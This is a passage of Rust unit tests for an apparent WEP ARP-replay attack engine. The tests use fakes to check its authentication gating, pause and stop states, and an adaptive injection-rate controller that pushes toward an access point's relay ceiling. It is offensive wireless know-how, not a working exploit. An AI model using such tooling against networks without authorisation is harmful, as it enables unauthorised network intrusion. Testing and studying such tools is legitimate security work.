    fn unassociated_blocks_tx() {
        // We only inject once ensure_associated() succeeds: a failing one
        // (can't fake-auth) holds TX at 'waiting-auth' with nothing sent.
        let coll = FakeCollector::new(&[(0xaa, 5)], vec![good()], true);
        let (mut engine, mut iface) = replay(coll, None);
        let mut auth = fake_auth(false); // failing + backoff
        engine.start(&mut iface);
        let store = iface.collector.clone();

        engine.run_once(&mut iface, &mut auth, store.as_ref());

        assert_eq!(engine.state(), ReplayState::WaitingAuth);
        assert_eq!(engine.stats_snapshot().injected, 0);
    }

    #[test]
    fn pause_resume() {
        let coll = FakeCollector::new(&[(0xaa, 5)], vec![good()], true);
        let (mut engine, mut iface) = replay(coll, None);
        let mut auth = fake_auth(true);
        engine.start(&mut iface);
        engine.pause();
        let store = iface.collector.clone();

        engine.run_once(&mut iface, &mut auth, store.as_ref());

        assert_eq!(engine.state(), ReplayState::Paused);
        engine.resume();
        engine.stop(&mut iface);
    }

    #[test]
    fn start_stop_unregisters_the_echo_watcher() {
        let (mut engine, mut iface) = replay(FakeCollector::new(&[], vec![], true), None);
        engine.start(&mut iface);
        assert!(engine.is_active());
        assert_eq!(iface.sub_count(), 1);
        engine.stop(&mut iface);
        assert!(!engine.is_active());
        assert_eq!(iface.sub_count(), 0);
    }

    // ---- climb-with-peak-memory rate controller --------------------------------
    // Drive maybe_adjust_rate directly: set state=Replaying + this window's
    // echo rate, call it. Setting echo_ewma == last_echo_rate makes the
    // internal EWMA an identity, so asserts are exact.

    fn ctrl(target: f64, best_echo: f64, best_target: f64, echo: f64) -> WepArpReplay {
        let (mut engine, _iface) = replay(FakeCollector::new(&[], vec![], true), None);
        engine.state = ReplayState::Replaying;
        engine.ctrl_climbing = true;
        engine.ctrl_misses = 0;
        engine.ctrl_target = target;
        engine.best_echo = best_echo;
        engine.best_target = best_target;
        engine.echo_ewma = echo; // == last, so the EWMA update is an identity
        engine.last_echo_rate = echo;
        engine
    }

    #[test]
    fn ctrl_climbs_when_echo_improves() {
        let mut engine = ctrl(100.0, 50.0, 100.0, 100.0);
        engine.maybe_adjust_rate();
        assert_eq!(engine.best_echo, 100.0);
        assert_eq!(engine.best_target, 100.0); // new peak remembered
        assert_eq!(engine.ctrl_target, 125.0); // 100 * CTRL_GROW, keep climbing
        assert!(engine.ctrl_climbing);
    }

    #[test]
    fn ctrl_settles_back_after_two_bad_windows() {
        // Climbed past the peak; echoes dropped. One bad window is tolerated
        // (relay lag); the second snaps back to best_target and stops climbing.
        let mut engine = ctrl(156.0, 100.0, 100.0, 60.0);
        engine.maybe_adjust_rate();
        assert!(engine.ctrl_climbing);
        assert_eq!(engine.ctrl_misses, 1); // one lagged window tolerated
        engine.echo_ewma = 60.0;
        engine.last_echo_rate = 60.0;
        engine.maybe_adjust_rate();
        assert!(!engine.ctrl_climbing);
        assert_eq!(engine.ctrl_target, 100.0); // settled back to the remembered peak
    }

    #[test]
    fn ctrl_holds_then_reprobes() {
        let mut engine = ctrl(100.0, 100.0, 100.0, 100.0);
        engine.ctrl_climbing = false;
        engine.ctrl_since_probe = CTRL_REPROBE_WINDOWS - 1;
        engine.maybe_adjust_rate();
        assert!(engine.ctrl_climbing);
        assert_eq!(engine.ctrl_since_probe, 0); // re-probe kicked in
    }

    #[test]
    fn ctrl_below_ceiling_climbs_toward_all_gas() {
        // Echoes keep rising with the target (below the AP's relay ceiling):
        // the target grows every window → drives toward all-gas rather than
        // settling low (the naive pace-to-echo failure).
        let mut engine = ctrl(100.0, 0.0, 100.0, 100.0);
        let mut seen = Vec::new();
        for _ in 0..4 {
            engine.maybe_adjust_rate();
            seen.push(engine.ctrl_target);
            engine.echo_ewma *= 1.5; // echoes keep improving
            engine.last_echo_rate = engine.echo_ewma;
        }
        let mut sorted = seen.clone();
        sorted.sort_by(|a, b| a.partial_cmp(b).expect("finite"));
        assert_eq!(seen, sorted); // monotonically climbing
        assert!(seen[3] > seen[0]);
        assert!(engine.ctrl_climbing);
    }

    #[test]
    fn ctrl_ignored_when_not_replaying() {
        let mut engine = ctrl(100.0, 50.0, 100.0, 100.0);
        engine.state = ReplayState::Testing;
        engine.maybe_adjust_rate();
        assert_eq!(engine.ctrl_target, 100.0); // untouched while not replaying
    }
}
